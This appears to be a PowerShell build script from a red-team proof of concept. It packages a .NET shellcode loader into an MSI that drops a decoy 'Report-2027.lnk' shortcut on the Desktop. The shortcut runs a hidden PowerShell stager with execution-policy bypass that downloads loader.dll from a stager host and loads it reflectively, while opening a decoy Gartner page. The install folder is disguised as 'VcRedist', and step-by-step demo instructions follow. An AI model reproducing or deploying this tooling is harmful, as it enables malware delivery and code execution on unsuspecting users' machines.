param(
    [string]$Shellcode,
    [ValidateSet("auto","x64","x86")]
    [string]$Arch = "auto",
    [string]$InstallDir = '[%LOCALAPPDATA]\VcRedist',
    [string]$StagerHost = "127.0.0.1",
    [int]$StagerPort = 8000
)

$ErrorActionPreference = "Stop"

# Auto-detect arch from shellcode filename
if ($Arch -eq "auto") {
    if ($Shellcode -and (Split-Path $Shellcode -Leaf) -match '86') { $Arch = "x86" }
    else { $Arch = "x64" }
}
$baseDir = Split-Path -Parent (Split-Path -Parent (Split-Path -Parent $PSScriptRoot))
$pocDir = $PSScriptRoot

# Resolve shellcode path
if (-not $Shellcode) {
    if ($Arch -eq "x64") { $Shellcode = Join-Path $baseDir "shellcode\calc64.bin" }
    else { $Shellcode = Join-Path $baseDir "shellcode\calc86.bin" }
}

if (-not [System.IO.Path]::IsPathRooted($Shellcode)) {
    $candidates = @(
        (Join-Path $baseDir $Shellcode),
        (Join-Path $pocDir $Shellcode)
    )
    $resolved = $candidates | Where-Object { Test-Path $_ } | Select-Object -First 1
    if ($resolved) { $Shellcode = $resolved }
}

if (-not (Test-Path $Shellcode)) {
    Write-Error "Shellcode file not found: $Shellcode"
    exit 1
}

Write-Host "`n[+] Shellcode    : $Shellcode" -ForegroundColor Cyan
Write-Host "[+] Arch         : $Arch" -ForegroundColor Cyan
Write-Host "[+] InstallDir   : $InstallDir" -ForegroundColor Cyan
Write-Host "[+] Stager URL   : http://${StagerHost}:${StagerPort}/loader.dll" -ForegroundColor Cyan

$loader  = Join-Path $baseDir "loader\generateLoader.py"
$candle  = Join-Path $baseDir "tools\wix\candle.exe"
$light   = Join-Path $baseDir "tools\wix\light.exe"
$python  = "uv"

$buildDir = Join-Path $pocDir "build"
if (-not (Test-Path $buildDir)) { New-Item -ItemType Directory -Path $buildDir | Out-Null }

$wxsSrc   = Join-Path $pocDir "src\poc-5-lnk.wxs"
$wxsBuild = Join-Path $buildDir "poc-5-lnk.wxs"
$msiOut   = Join-Path $buildDir "poc-5-lnk.msi"
$wwwDir   = Join-Path $pocDir "www"
$wwwDll   = Join-Path $wwwDir "loader.dll"

# Step 1: Build .NET DLL shellcode loader for HTTP hosting
Write-Host "`n[+] Step 1: Building .NET DLL shellcode loader..." -ForegroundColor Green
if (-not (Test-Path $wwwDir)) { New-Item -ItemType Directory -Path $wwwDir | Out-Null }
& $python run --project (Split-Path $loader) $loader $Shellcode -o $wwwDll -c $Arch -dv v4 -t createthread

# Step 2: Build LNK arguments
$stagerCmd = "`$d=(New-Object Net.WebClient).DownloadData('http://${StagerHost}:${StagerPort}/loader.dll');[\[]Reflection.Assembly]::Load(`$d);[\[]CustomActions.CustomAction]::Execute()"
$decoyUrl = "https://www.gartner.com/en/articles/top-technology-trends-2027"
$lnkArgs = "/c start /min powershell.exe -ep bypass -w hidden -c `"$stagerCmd`" & explorer `"$decoyUrl`""

# XML-escape for attribute insertion (preserve MSI [\[] escapes)
$lnkArgsXml = $lnkArgs.Replace("&", "&amp;").Replace('"', "&quot;").Replace("[\[]", "[\[]")

# Step 3: Prepare WXS
Write-Host "`n[+] Step 2: Preparing WXS with fresh GUIDs and stager URL..." -ForegroundColor Green
$guid = [guid]::NewGuid().ToString().ToUpper()
$componentGuid1 = [guid]::NewGuid().ToString().ToUpper()
$componentGuid2 = [guid]::NewGuid().ToString().ToUpper()
$wxsContent = Get-Content $wxsSrc -Raw
$wxsContent = $wxsContent -replace "AAAAAAAA-BBBB-CCCC-DDDD-EEEEEEEEEEEE", $guid
$wxsContent = $wxsContent -replace "CHANGEME_4", $componentGuid1
$wxsContent = $wxsContent.Replace('[%LOCALAPPDATA]\VcRedist', $InstallDir)
$wxsContent = $wxsContent -replace "CHANGEME_7", $componentGuid2
$wxsContent = $wxsContent.Replace("%%LNK_ARGUMENTS%%", $lnkArgsXml)
Set-Content -Path $wxsBuild -Value $wxsContent -Encoding UTF8

# Step 4: Compile
Write-Host "`n[+] Step 3: Compiling .wxs into .wixobj..." -ForegroundColor Green
& $candle $wxsBuild -arch $Arch -out "$buildDir\"
$wixobj = $wxsBuild -replace "\.wxs$", ".wixobj"

# Step 5: Link
Write-Host "`n[+] Step 4: Linking .wixobj into .msi..." -ForegroundColor Green
& $light -ext WixUIExtension -cultures:en-us -dcl:high -out $msiOut $wixobj

Remove-Item "$buildDir\*.wixpdb" -Force -ErrorAction SilentlyContinue
Remove-Item "$buildDir\*.wixobj" -Force -ErrorAction SilentlyContinue

Write-Host "`n[+] Done: $msiOut" -ForegroundColor Green
Write-Host ""
Write-Host "[*] DEMO STEPS:" -ForegroundColor Yellow
Write-Host "    1. Start web server:  cd $wwwDir && uv run --no-project -m http.server $StagerPort" -ForegroundColor Yellow
Write-Host "    2. Install MSI:       run.bat  (drops Report-2027.lnk to Desktop)" -ForegroundColor Yellow
Write-Host "    3. Double-click Report-2027.lnk on Desktop -> shellcode + decoy URL" -ForegroundColor Yellow
Write-Host "    4. Cleanup:           cleanup.bat  (removes LNK and uninstalls)" -ForegroundColor Yellow
